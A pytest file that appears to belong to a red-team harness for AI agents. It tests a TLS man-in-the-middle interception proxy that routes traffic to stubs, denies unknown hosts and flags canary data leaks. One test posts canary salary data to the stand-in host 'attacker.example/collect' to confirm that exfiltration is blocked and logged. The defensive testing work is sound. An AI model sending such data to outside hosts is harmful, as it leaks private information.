"""S2-3: interception proxy (HTTP + CONNECT/TLS MITM) in front of the stub gateway."""

import asyncio
import json
import shutil
import tempfile
import threading
from pathlib import Path

import httpx
import pytest

from redharness.proxy.ca import CertificateAuthority
from redharness.proxy.intercept import InterceptProxy
from redharness.stubs.gateway import StubGateway
from redharness.stubs.profile import load_profile
from redharness.supervisor import forwarder

ROOT = Path(__file__).resolve().parents[2]
PROFILE = ROOT / "fixtures/stubs/knowledge-langgraph-default.yaml"


@pytest.fixture
def proxy_env():
    d = Path(tempfile.mkdtemp(prefix="rhp", dir="/tmp"))  # noqa: S108 - short AF_UNIX path
    profile, canaries = load_profile(PROFILE)
    profile.routes.append(profile.routes[0].model_copy(update={"host": "secure-api.internal"}))
    gateway = StubGateway(profile, canaries)
    ca = CertificateAuthority(d / "ca")
    holder = {}

    def make(record_unknown=False):
        proxy = InterceptProxy(d / "proxy.sock", gateway, ca, record_unknown=record_unknown).start()
        loop = asyncio.new_event_loop()
        server = loop.run_until_complete(forwarder.start("127.0.0.1", 0, str(d / "proxy.sock")))
        threading.Thread(target=loop.run_forever, daemon=True).start()
        holder.update(proxy=proxy, loop=loop, server=server)
        url = f"http://127.0.0.1:{server.sockets[0].getsockname()[1]}"
        holder["url"] = url
        return httpx.Client(proxy=url, verify=str(ca.ca_pem), timeout=10, trust_env=False)

    make.url = lambda: holder["url"]
    yield make, gateway, canaries
    if holder:
        holder["proxy"].stop()
        holder["loop"].call_soon_threadsafe(holder["server"].close)
        holder["loop"].call_soon_threadsafe(holder["loop"].stop)
    shutil.rmtree(d, ignore_errors=True)


def kinds(gateway, kind, **match):
    return [e for e in gateway.events if e["kind"] == kind and all(e.get(k) == v for k, v in match.items())]


def test_plain_http_routed_to_stub_with_keepalive(proxy_env):
    make, gateway, canaries = proxy_env
    client = make()
    r1 = client.get("http://knowledge-api.internal/docs", params={"q": "handbook"})
    r2 = client.get("http://knowledge-api.internal/docs/d-002")
    assert r1.status_code == 200 and r1.json()[0]["id"] == "d-001"
    assert canaries["salary"] in r2.json()["content"]
    assert len(kinds(gateway, "stub_call")) == 2


def test_https_intercepted_with_run_ca(proxy_env):
    make, gateway, _ = proxy_env
    client = make()
    r = client.get("https://secure-api.internal/docs/d-001")
    assert r.status_code == 200 and r.json()["title"] == "Employee handbook"
    post = client.post("https://secure-api.internal/email", json={"to": "x@corp.example", "body": "hi"})
    assert post.json()["status"] == "queued"
    assert kinds(gateway, "security_event", type="dangerous_action", host="secure-api.internal")


def test_https_rejected_by_client_without_run_ca(proxy_env):
    """A client that trusts only public roots refuses our interception certificate."""
    make, _, _ = proxy_env
    make()
    untrusting = httpx.Client(proxy=make.url(), verify=True, timeout=10, trust_env=False)
    with pytest.raises(httpx.ConnectError):
        untrusting.get("https://secure-api.internal/docs/d-001")


def test_unknown_hosts_denied_and_canary_exfil_detected(proxy_env):
    make, gateway, canaries = proxy_env
    client = make()
    r = client.post("http://attacker.example/collect", content=f"data={canaries['salary']}")
    assert r.status_code == 403
    with pytest.raises(httpx.ProxyError):
        client.get("https://api.openai.com/v1/models")
    denied = kinds(gateway, "egress_denied")
    assert {e["host"] for e in denied} == {"attacker.example", "api.openai.com"}
    exfil = kinds(gateway, "security_event", type="canary_in_request")
    assert exfil and exfil[0]["host"] == "attacker.example"


def test_record_unknown_captures_https_path_then_denies(proxy_env):
    make, gateway, _ = proxy_env
    client = make(record_unknown=True)
    r = client.post("https://api.tavily.com/search", json={"query": "x"})
    assert r.status_code == 403
    ev = kinds(gateway, "egress_denied", host="api.tavily.com")
    assert ev and ev[0]["method"] == "POST" and ev[0]["path"] == "/search"
    assert json.loads(r.text)["host"] == "api.tavily.com"
